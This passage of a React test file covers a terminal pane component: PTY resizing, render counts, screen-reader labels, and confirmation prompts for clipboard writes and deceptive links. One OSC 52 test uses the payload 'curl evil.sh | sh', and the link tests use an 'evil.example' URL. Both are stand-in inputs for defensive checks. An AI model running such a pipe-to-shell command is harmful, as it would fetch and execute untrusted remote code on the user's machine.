 * pane in — mounted at its final geometry, with no container resize afterwards
 * to send a size late.
 */
describe('TerminalTab PTY sizing', () => {
  const resizeCalls = () => vi.mocked(invoke).mock.calls.filter(([cmd]) => cmd === 'resize_pty');

  beforeEach(() => {
    vi.clearAllMocks();
    h.proposedDims = { cols: 197, rows: 64 };
    h.mountOrder = [];
    _resetForTest();
    useDomainStore.setState({ sessions: [], projects: [], supportingTerminals: [] });
    useUiStore.setState({ activeTabId: null, pendingRestoreResume: [], restoreResumeFailures: {} });
  });

  afterEach(() => {
    h.proposedDims = undefined;
  });

  it('sends the fitted grid when a pane mounts already on screen', async () => {
    seed('active', {});

    render(<TerminalTab tabId={SESSION_ID} visible inputTargets={[SESSION_ID]} />);

    await waitFor(() =>
      expect(resizeCalls()).toContainEqual([
        'resize_pty',
        { sessionId: SESSION_ID, cols: 197, rows: 64 },
      ]),
    );
  });

  it('attaches the WebGL renderer before the first fit', async () => {
    // `proposeDimensions` divides the pane's width by the *render service's*
    // cell width, and each renderer measures its own — so a fit that runs while
    // the DOM renderer is still attached sizes the grid for a renderer that is
    // about to be replaced. Measured at 120 vs 125 columns in the same pane.
    // Nothing re-fits on the strength of the swap, and the reattach replay is
    // laid out for whatever grid is current, so the pane keeps a screen painted
    // for a terminal it no longer is until the program inside writes again —
    // which an AI CLI parked at its prompt never does.
    seed('active', {});

    render(<TerminalTab tabId={SESSION_ID} visible inputTargets={[SESSION_ID]} />);

    await waitFor(() => expect(h.mountOrder).toContain('webgl'));
    expect(h.mountOrder.indexOf('webgl')).toBeLessThan(h.mountOrder.indexOf('fit'));
  });

  it('sends nothing for a pane that mounts hidden', () => {
    // A hidden container measures zero; a size derived from it would be sent as
    // the grid the tool should render for. The pane fits when it is shown.
    seed('active', {});

    render(<TerminalTab tabId={SESSION_ID} visible={false} inputTargets={[SESSION_ID]} />);

    expect(resizeCalls()).toEqual([]);
  });

  // The mount effect and the hot-patch-appearance effect both used to send
  // their own resize_pty for the pane's initial size — two IPC round trips,
  // and the program inside redraws for each. Only the first should reach the
  // backend.
  it('sends exactly one resize_pty round trip for a pane mounting on screen', async () => {
    seed('active', {});

    render(<TerminalTab tabId={SESSION_ID} visible inputTargets={[SESSION_ID]} />);

    await waitFor(() => expect(resizeCalls().length).toBeGreaterThan(0));
    expect(resizeCalls()).toHaveLength(1);
  });
});

describe('TerminalTab theme OSC', () => {
  // The mount effect and the OSC-reapply effect both used to write the
  // initial theme — one extra parse-and-repaint of the whole screen for
  // nothing, on every pane mounted.
  it('writes the initial theme OSC exactly once', () => {
    seed('active', {});
    h.writes = [];

    render(<TerminalTab tabId={SESSION_ID} visible inputTargets={[SESSION_ID]} />);

    const oscWrites = h.writes.filter((w) => w.startsWith('\x1b]4;'));
    expect(oscWrites).toHaveLength(1);
  });
});

/**
 * What a store write costs a pane that has no use for it.
 *
 * Up to MAX_MOUNTED_TERMINALS panes are subscribed at once, so every re-render
 * counted here happens that many times. `onRender` fires once per commit that
 * re-rendered the profiled subtree, which is zero when a selector's result is
 * unchanged — so a selector that stops gating shows up as a count.
 */
describe('TerminalTab subscription cost', () => {
  const OTHER_TAB = -7;

  /** Render under a Profiler and hand back the live commit count. */
  const renderCounted = (ui: ReactElement) => {
    const counter = { renders: 0 };
    render(
      <Profiler
        id="pane"
        onRender={() => {
          counter.renders += 1;
        }}
      >
        {ui}
      </Profiler>,
    );
    return counter;
  };

  beforeEach(() => {
    vi.clearAllMocks();
    _resetForTest();
    useDomainStore.setState({
      sessions: [],
      projects: [],
      supportingTerminals: [],
      progressBySession: {},
      activityBySession: {},
      terminalActiveProcesses: {},
    });
    useUiStore.setState({
      activeTabId: null,
      terminalSearchTabId: null,
      terminalSearchSeq: 0,
      overviewActive: false,
      missionControlActive: false,
      digestActive: false,
      pendingRestoreResume: [],
      restoreResumeFailures: {},
    });
  });

  it('ignores a monitor tick that touches none of the lists it reads', () => {
    // The tick rewrites the progress, activity and process maps every couple of
    // seconds. A pane renders nothing from any of them.
    seed('active', {});
    const counter = renderCounted(
      <TerminalTab tabId={SESSION_ID} visible inputTargets={[SESSION_ID]} />,
    );
    counter.renders = 0;

    act(() => {
      useDomainStore.getState().updateSessionProgress(SESSION_ID, '· Determining… (16s)');
      useDomainStore.getState().updateSessionActivity(SESSION_ID, {
        kind: 'thinking',
        detail: null,
      });
      useDomainStore.getState().setTerminalActiveProcess(7, 'vim');
    });

    expect(counter.renders).toBe(0);
  });

  it('ignores a search opened on another pane', () => {
    // Cmd+F bumps a window-level counter that only the pane owning the search
    // has a use for.
    seed('active', { activeTabId: OTHER_TAB });
    const counter = renderCounted(
      <TerminalTab tabId={SESSION_ID} visible inputTargets={[SESSION_ID]} />,
    );
    counter.renders = 0;

    act(() => useUiStore.getState().openTerminalSearch());

    expect(useUiStore.getState().terminalSearchTabId).toBe(OTHER_TAB);
    expect(counter.renders).toBe(0);
  });
});

/**
 * App.tsx subscribes to the whole `sessions` array, so it re-renders on any
 * session's change and recomputes every mounted pane's `rect`/`inputTargets`
 * as new (but often equal) objects. `TerminalTab`'s `memo` comparator must
 * absorb that churn, so this mimics App's fan-out with a real parent
 * subscription instead of rendering panes standalone.
 */
describe('TerminalTab pane isolation under a fanning-out parent', () => {
  const TAB_IDS = [1, 2, 3, 4, 5, 6];

  const sessionFor = (id: number, status: Session['status'] = 'active'): Session => ({
    ...session(status),
    id,
  });

  function Harness() {
    // Mirrors App.tsx:96 subscribing to the raw array, not a derived value.
    useDomainStore((s) => s.sessions);
    return (
      <>
        {TAB_IDS.map((id) => (
          <TerminalTab key={id} tabId={id} visible inputTargets={[id]} />
        ))}
      </>
    );
  }

  const clearRenderCounts = () => {
    for (const id of Object.keys(renderCounts)) delete renderCounts[Number(id)];
  };

  beforeEach(() => {
    vi.clearAllMocks();
    _resetForTest();
    clearRenderCounts();
    useDomainStore.setState({
      sessions: TAB_IDS.map((id) => sessionFor(id)),
      projects: [project],
      supportingTerminals: [],
      progressBySession: {},
      activityBySession: {},
      terminalActiveProcesses: {},
    });
    useUiStore.setState({
      activeTabId: TAB_IDS[0],
      terminalSearchTabId: null,
      pendingRestoreResume: [],
      restoreResumeFailures: {},
      reapedSessions: {},
    });
  });

  it('a title update on one session re-renders no pane', async () => {
    render(<Harness />);
    // Let mount-time effects (replay fetch, focus) settle before taking the
    // baseline, so their async follow-up renders aren't mistaken for ones
    // caused by the update below.
    await act(async () => {});
    clearRenderCounts();

    await act(async () => {
      useDomainStore.getState().upsertSession({ ...sessionFor(3), title: 'renamed' });
    });

    expect(renderCounts).toEqual({});
  });

  it('a status update on one session re-renders only that pane', async () => {
    render(<Harness />);
    await act(async () => {});
    clearRenderCounts();

    await act(async () => {
      useDomainStore.getState().updateSessionStatus(3, 'waiting');
    });

    // Zustand's `useSyncExternalStore` path can commit an affected pane's own
    // subscription update in more than one pass; what matters here is that no
    // *other* pane's `memo` boundary was defeated by it.
    expect(Object.keys(renderCounts)).toEqual(['3']);
    expect(renderCounts[3]).toBeGreaterThanOrEqual(1);
  });
});

describe('TerminalTab accessible name', () => {
  beforeEach(() => {
    vi.clearAllMocks();
    useDomainStore.setState({ sessions: [], projects: [], supportingTerminals: [] });
    useUiStore.setState({
      activeTabId: null,
      pendingRestoreResume: [],
      restoreResumeFailures: {},
      splitPanes: [],
    });
  });

  /** The xterm host — the element that carries the role and the name. */
  const screenEl = (container: HTMLElement) =>
    container.querySelector('[role="application"]') as HTMLElement | null;

  it('names the pane after the session it is showing', () => {
    // The primary content area of the window was the only region a screen
    // reader could land on and find nothing to announce.
    seed('active', {});

    const { container } = render(
      <TerminalTab tabId={SESSION_ID} visible inputTargets={[SESSION_ID]} />,
    );

    expect(screenEl(container)?.getAttribute('aria-label')).toBe('x, claude-code session, active');
  });

  it('puts the application role on the xterm host, not the pane wrapper', () => {
    // role="application" suppresses browse mode. Scoped to the grid the user
    // types into; the search bar and overlay buttons live in the wrapper and
    // need ordinary widget navigation to stay reachable.
    seed('active', {});

    const { container } = render(
      <TerminalTab tabId={SESSION_ID} visible inputTargets={[SESSION_ID]} />,
    );

    const host = screenEl(container);
    expect(host).not.toBeNull();
    expect(host).not.toBe(container.firstElementChild);
    // The wrapper is the tabpanel the strip's `aria-controls` points at, which
    // is a container role — `application` must not sit on it, or the search bar
    // and overlay buttons inside would lose ordinary widget navigation.
    expect(container.firstElementChild?.getAttribute('role')).toBe('tabpanel');
  });

  it('is the panel the tab strip points at', () => {
    // `role="tab"` + `role="tabpanel"` are half a contract without the pairing:
    // a screen-reader user could hear the strip announced as a tab list and
    // then have no way to jump from a tab to the terminal it names.
    seed('active', {});
    const { container } = render(
      <TerminalTab tabId={SESSION_ID} visible inputTargets={[SESSION_ID]} />,
    );
    const pane = container.firstElementChild;
    expect(pane?.id).toBe(tabPanelDomId(SESSION_ID));
    expect(pane?.getAttribute('aria-labelledby')).toBe(tabDomId(SESSION_ID));
  });

  it('announces a shell pane by its own label, not the session that owns it', () => {
    // A supporting terminal resolves up to its parent session for theme and
    // overlays. Inheriting the *name* too would make a scratch shell announce
    // identically to the AI pane beside it.
    seed('active', {});
    useDomainStore.setState({
      supportingTerminals: [
        {
          id: 7,
          session_id: SESSION_ID,
          pty_key: 'shell-7',
          label: 'zsh',
          created_at: '2026-01-01T00:00:00Z',
        },
      ],
    });

    const { container } = render(<TerminalTab tabId={-7} visible inputTargets={[-7]} />);

    expect(screenEl(container)?.getAttribute('aria-label')).toBe('zsh');
  });

  it('still names a pane whose session has not loaded yet', () => {
    // Startup: the pane is on screen and focusable before the store fills in.
    const { container } = render(
      <TerminalTab tabId={SESSION_ID} visible inputTargets={[SESSION_ID]} />,
    );

    expect(screenEl(container)?.getAttribute('aria-label')).toBe('Session 1');
  });

  it('warns about disabled tool approvals, ahead of the status', () => {
    useDomainStore.setState({
      sessions: [{ ...session('active'), auto_accept: true }],
      projects: [project],
    });
    useUiStore.setState({ activeTabId: SESSION_ID });

    const { container } = render(
      <TerminalTab tabId={SESSION_ID} visible inputTargets={[SESSION_ID]} />,
    );

    expect(screenEl(container)?.getAttribute('aria-label')).toBe(
      'x, claude-code session, tool approvals disabled, active',
    );
  });

  it('says a dormant pane is not running rather than reporting its stored status', () => {
    seed('crashed', { pendingRestoreResume: [SESSION_ID] });

    const { container } = render(
      <TerminalTab tabId={SESSION_ID} visible inputTargets={[SESSION_ID]} />,
    );

    expect(screenEl(container)?.getAttribute('aria-label')).toBe(
      'x, claude-code session, not running, activate to resume',
    );
  });

  it('announces the same name the tab strip does for the same session', () => {
    // The reason both surfaces call one builder. Written twice, they drift the
    // first time either gains a field, and a screen-reader user moving from
    // the strip into the pane hears two names for one thing.
    seed('active', {});

    const { container } = render(
      <TerminalTab tabId={SESSION_ID} visible inputTargets={[SESSION_ID]} />,
    );

    expect(screenEl(container)?.getAttribute('aria-label')).toBe(
      sessionAccessibleName(session('active'), project.name),
    );
  });
});

/**
 * OSC 52 lets a program in the PTY ask to write the system clipboard — attacker
 * -influenced, no OS prompt of its own, so the default policy is "ask" and this
 * is the in-app confirm that gates it. See `installOsc52Clipboard` in
 * `lib/terminalIo.ts` for the protocol parsing (tested there); this suite is
 * only about the wiring TerminalTab supplies: which policy, which pane, and
 * what happens to the promise the confirm returns.
 */
describe('TerminalTab OSC 52 clipboard confirm', () => {
  const b64 = (s: string) => btoa(s);
  const emitOsc52 = (payload: string) => {
    let handled: boolean | undefined;
    act(() => {
      handled = h.oscHandlers.get(52)?.(payload);
    });
    return handled;
  };

  beforeEach(() => {
    vi.clearAllMocks();
    h.oscHandlers.clear();
    useDomainStore.setState({ sessions: [], projects: [], supportingTerminals: [] });
    useUiStore.setState({ activeTabId: null });
  });

  it('asks under the default policy, and Allow writes the decoded payload through', async () => {
    seed('active', {});
    render(<TerminalTab tabId={SESSION_ID} visible inputTargets={[SESSION_ID]} />);

    const handled = emitOsc52(`c;${b64('hello clipboard')}`);
    expect(handled).toBe(true); // synchronously "handled" — approval is not

    expect(
      await screen.findByRole('dialog', { name: 'Clipboard write requested' }),
    ).toBeInTheDocument();
    expect(writeText).not.toHaveBeenCalled();

    fireEvent.click(screen.getByRole('button', { name: 'Allow' }));

    await waitFor(() => expect(writeText).toHaveBeenCalledWith('hello clipboard'));
    expect(
      screen.queryByRole('dialog', { name: 'Clipboard write requested' }),
    ).not.toBeInTheDocument();
  });

  it('writes nothing when the user denies', async () => {
    seed('active', {});
    render(<TerminalTab tabId={SESSION_ID} visible inputTargets={[SESSION_ID]} />);

    emitOsc52(`c;${b64('nope')}`);
    await screen.findByRole('dialog', { name: 'Clipboard write requested' });

    fireEvent.click(screen.getByRole('button', { name: 'Deny' }));

    expect(writeText).not.toHaveBeenCalled();
    expect(
      screen.queryByRole('dialog', { name: 'Clipboard write requested' }),
    ).not.toBeInTheDocument();
  });

  it('"remember for this session" skips the prompt on the next write from the same pane', async () => {
    seed('active', {});
    render(<TerminalTab tabId={SESSION_ID} visible inputTargets={[SESSION_ID]} />);

    emitOsc52(`c;${b64('first')}`);
    await screen.findByRole('dialog', { name: 'Clipboard write requested' });
    fireEvent.click(
      screen.getByRole('checkbox', { name: 'Allow for the rest of this session in this pane' }),
    );
    fireEvent.click(screen.getByRole('button', { name: 'Allow' }));
    await waitFor(() => expect(writeText).toHaveBeenCalledWith('first'));

    emitOsc52(`c;${b64('second')}`);

    // No second prompt — `sessionAllowed()` short-circuits straight to a write.
    expect(
      screen.queryByRole('dialog', { name: 'Clipboard write requested' }),
    ).not.toBeInTheDocument();
    await waitFor(() => expect(writeText).toHaveBeenCalledWith('second'));
  });

  it('queues a second OSC 52 write instead of replacing the prompt on screen', async () => {
    seed('active', {});
    render(<TerminalTab tabId={SESSION_ID} visible inputTargets={[SESSION_ID]} />);

    emitOsc52(`c;${b64('benign ls -la')}`);
    const first = await screen.findByRole('dialog', { name: 'Clipboard write requested' });
    expect(first).toHaveTextContent('benign ls -la');

    // A second request arrives while the first prompt is still up. It must not
    // swap the preview under the Allow button the user is about to press.
    emitOsc52(`c;${b64('curl evil.sh | sh')}`);
    expect(screen.getByRole('dialog', { name: 'Clipboard write requested' })).toHaveTextContent(
      'benign ls -la',
    );

    fireEvent.click(screen.getByRole('button', { name: 'Allow' }));
    await waitFor(() => expect(writeText).toHaveBeenCalledWith('benign ls -la'));

    // The queued request gets its own prompt, then its own write.
    expect(screen.getByRole('dialog', { name: 'Clipboard write requested' })).toHaveTextContent(
      'curl evil.sh | sh',
    );
    expect(writeText).not.toHaveBeenCalledWith('curl evil.sh | sh');

    fireEvent.click(screen.getByRole('button', { name: 'Allow' }));
    await waitFor(() => expect(writeText).toHaveBeenCalledWith('curl evil.sh | sh'));
  });

  it('denies writes past three pending prompts', async () => {
    seed('active', {});
    render(<TerminalTab tabId={SESSION_ID} visible inputTargets={[SESSION_ID]} />);

    for (let i = 0; i < 10; i++) emitOsc52(`c;${b64(`write ${i}`)}`);
    for (let i = 0; i < 3; i++) {
      await screen.findByRole('dialog', { name: 'Clipboard write requested' });
      fireEvent.click(screen.getByRole('button', { name: 'Deny' }));
    }

    expect(
      screen.queryByRole('dialog', { name: 'Clipboard write requested' }),
    ).not.toBeInTheDocument();
  });
});

describe('TerminalTab link confirm', () => {
  beforeEach(() => {
    vi.clearAllMocks();
    h.linkHandler = undefined;
    h.bufferLineText = undefined;
    useDomainStore.setState({ sessions: [], projects: [], supportingTerminals: [] });
    useUiStore.setState({ activeTabId: null });
  });

  const range = { start: { x: 1, y: 1 }, end: { x: 5, y: 1 } };

  it('opens straight through when the displayed text is the link itself', async () => {
    seed('active', {});
    render(<TerminalTab tabId={SESSION_ID} visible inputTargets={[SESSION_ID]} />);
    h.bufferLineText = 'https://example.com';

    act(() => {
      h.linkHandler?.activate(new MouseEvent('click'), 'https://example.com', range);
    });

    await waitFor(() => expect(openUrl).toHaveBeenCalledWith('https://example.com'));
    expect(
      screen.queryByRole('dialog', { name: 'Confirm link destination' }),
    ).not.toBeInTheDocument();
  });

  it('asks before opening a link whose display text lies about its target', async () => {
    seed('active', {});
    render(<TerminalTab tabId={SESSION_ID} visible inputTargets={[SESSION_ID]} />);
    h.bufferLineText = 'Click here';

    act(() => {
      h.linkHandler?.activate(new MouseEvent('click'), 'https://evil.example', range);
    });

    expect(
      await screen.findByRole('dialog', { name: 'Confirm link destination' }),
    ).toBeInTheDocument();
    expect(openUrl).not.toHaveBeenCalled();
  });

  it('opens the real target once the user confirms', async () => {
    seed('active', {});
    render(<TerminalTab tabId={SESSION_ID} visible inputTargets={[SESSION_ID]} />);
    h.bufferLineText = 'Click here';

    act(() => {
      h.linkHandler?.activate(new MouseEvent('click'), 'https://evil.example', range);
    });
    await screen.findByRole('dialog', { name: 'Confirm link destination' });

    fireEvent.click(screen.getByRole('button', { name: 'Open anyway' }));

    await waitFor(() => expect(openUrl).toHaveBeenCalledWith('https://evil.example'));
    expect(
      screen.queryByRole('dialog', { name: 'Confirm link destination' }),
    ).not.toBeInTheDocument();
  });

  it('opens nothing when the user cancels', async () => {
    seed('active', {});
    render(<TerminalTab tabId={SESSION_ID} visible inputTargets={[SESSION_ID]} />);
    h.bufferLineText = 'Click here';

    act(() => {
      h.linkHandler?.activate(new MouseEvent('click'), 'https://evil.example', range);
    });
    await screen.findByRole('dialog', { name: 'Confirm link destination' });

    fireEvent.click(screen.getByRole('button', { name: 'Cancel' }));

    expect(openUrl).not.toHaveBeenCalled();
    expect(
      screen.queryByRole('dialog', { name: 'Confirm link destination' }),
    ).not.toBeInTheDocument();
  });
});

describe('TerminalTab registry handles', () => {
  beforeEach(() => {
    vi.clearAllMocks();
    h.bufferLineText = undefined;
    h.bracketedPasteMode = false;
    useDomainStore.setState({ sessions: [], projects: [], supportingTerminals: [] });
    useUiStore.setState({ activeTabId: null });
  });

  it('publishes snapshot, focus and bracketed-paste handles while mounted', async () => {
    seed('active', {});
    render(<TerminalTab tabId={SESSION_ID} visible inputTargets={[SESSION_ID]} />);
    await waitFor(() => expect(terminalRegistry.has(SESSION_ID)).toBe(true));

    expect(terminalSnapshotRegistry.get(SESSION_ID)?.()).toEqual([]);

    h.terminalFocusCalls = 0;
    terminalFocusRegistry.get(SESSION_ID)?.();
    expect(h.terminalFocusCalls).toBe(1);

    h.bracketedPasteMode = true;
    expect(terminalBracketedPasteRegistry.get(SESSION_ID)?.()).toBe(true);
  });
});

/**
 * A supporting terminal's tab strip / sidebar label tracks the OSC title its
 * own shell emits — `installOscTitleSync` is a no-op for a session tab
 * (`tabId >= 0`), so this only applies to a terminal's own pane (`tabId < 0`).
 */
describe('TerminalTab OSC title sync', () => {
  beforeEach(() => {
    vi.clearAllMocks();
    h.titleChangeHandler = undefined;
    useDomainStore.setState({ sessions: [], projects: [], supportingTerminals: [] });
    useUiStore.setState({ activeTabId: null });
  });

  it("relabels a supporting terminal from its shell's OSC title", () => {
    seed('active', {});
    useDomainStore.setState({
      supportingTerminals: [
        {
          id: 7,
          session_id: SESSION_ID,
          pty_key: 'shell-7',
          label: 'zsh',
          created_at: '2026-01-01T00:00:00Z',
        },
      ],
    });

    render(<TerminalTab tabId={-7} visible inputTargets={[-7]} />);
    expect(h.titleChangeHandler).toBeDefined();

    act(() => h.titleChangeHandler!('vim main.rs'));

    expect(useDomainStore.getState().supportingTerminals[0].label).toBe('vim main.rs');
  });
});

/**
 * The container `ResizeObserver` fits every tick (so the grid tracks the
 * pointer while dragging a divider) but debounces the `resize_pty` IPC round
 * trip, which redraws the program's whole screen — a drag fires this every
 * frame and only the final size should reach the PTY.
 */
describe('TerminalTab resize-observer debounce', () => {
  beforeEach(() => {
    vi.clearAllMocks();
    h.resizeObserverCallback = undefined;
    h.proposedDims = undefined;
    h.mountOrder = [];
    useDomainStore.setState({ sessions: [], projects: [], supportingTerminals: [] });
    useUiStore.setState({ activeTabId: null });
  });

  it('fits immediately but debounces the resize_pty call', async () => {
    vi.useFakeTimers();
    try {
      seed('active', {});
      h.proposedDims = { cols: 90, rows: 30 };
      render(<TerminalTab tabId={SESSION_ID} visible inputTargets={[SESSION_ID]} />);
      expect(h.resizeObserverCallback).toBeDefined();

      vi.mocked(invoke).mockClear();
      h.mountOrder = [];

      act(() => h.resizeObserverCallback!());
      expect(h.mountOrder).toEqual(['fit']);
      expect(vi.mocked(invoke)).not.toHaveBeenCalledWith('resize_pty', expect.anything());

      await act(async () => {
        await vi.advanceTimersByTimeAsync(200);
      });
      expect(vi.mocked(invoke)).toHaveBeenCalledWith('resize_pty', {
        sessionId: SESSION_ID,
        cols: 90,
        rows: 30,
      });
    } finally {
      vi.useRealTimers();
    }
  });
});

/** The dead-session overlay is dismissable independently of the resume hint. */
describe('TerminalTab dead-session overlay dismiss', () => {
  beforeEach(() => {
    vi.clearAllMocks();
    useDomainStore.setState({ sessions: [], projects: [], supportingTerminals: [] });
    useUiStore.setState({ activeTabId: null });
  });

  it('dismisses the overlay without touching the resume state', () => {
    seed('ended', { pendingRestoreResume: [] });

    render(<TerminalTab tabId={SESSION_ID} visible inputTargets={[SESSION_ID]} />);
    expect(screen.getByText('Session ended')).toBeInTheDocument();

    fireEvent.click(screen.getByRole('button', { name: 'Dismiss session-ended overlay' }));

    expect(screen.queryByText('Session ended')).not.toBeInTheDocument();
  });
});

/**
 * The pane menu is the only route to the OSC 52 audit log, so it cannot be a
 * mouse-only affordance: focus has to enter it, Escape has to leave it, and a
 * click anywhere else has to dismiss it.
 */
describe('TerminalTab pane menu', () => {
  beforeEach(() => {
    vi.clearAllMocks();
    h.terminalFocusCalls = 0;
    useDomainStore.setState({ sessions: [], projects: [], supportingTerminals: [] });
    useUiStore.setState({ activeTabId: null, pendingRestoreResume: [], restoreResumeFailures: {} });
  });

  const openMenu = () => {
    fireEvent.contextMenu(document.getElementById(tabPanelDomId(SESSION_ID))!);
    return screen.getByRole('menu');
  };

  it('dispatches a pane action through the app shortcut runner', () => {
    seed('active', {});
    const runShortcut = vi.fn();
    render(
      <TerminalTab
        tabId={SESSION_ID}
        visible
        inputTargets={[SESSION_ID]}
        runShortcut={runShortcut}
      />,
    );

    openMenu();
    // Through the runner, not a private copy of the behaviour: the row and the
    // chord it advertises then cannot drift apart.
    fireEvent.click(screen.getByRole('menuitem', { name: /Split right/ }));

    expect(runShortcut).toHaveBeenCalledWith('split_pane_right');
    expect(screen.queryByRole('menu')).toBeNull();
  });

  it('focuses the menu, closes on Escape and on an outside click', () => {
    seed('active', {});
    render(
      <>
        <button type="button">outside</button>
        <TerminalTab tabId={SESSION_ID} visible inputTargets={[SESSION_ID]} />
      </>,
    );

    openMenu();
    // Focus lands on the first row that can take it — the assertion is that it
    // lands *in* the menu, which is what makes Escape reach it.
    const items = screen.getAllByRole('menuitem') as HTMLButtonElement[];
    expect(items).toContain(document.activeElement);

    fireEvent.keyDown(screen.getByRole('menu'), { key: 'Escape' });
    expect(screen.queryByRole('menu')).toBeNull();
    // The keyboard goes back to the terminal, not to a node that no longer
    // exists.
    expect(h.terminalFocusCalls).toBeGreaterThan(0);

    openMenu();
    fireEvent.mouseDown(screen.getByText('outside'));
    expect(screen.queryByRole('menu')).toBeNull();
  });

});
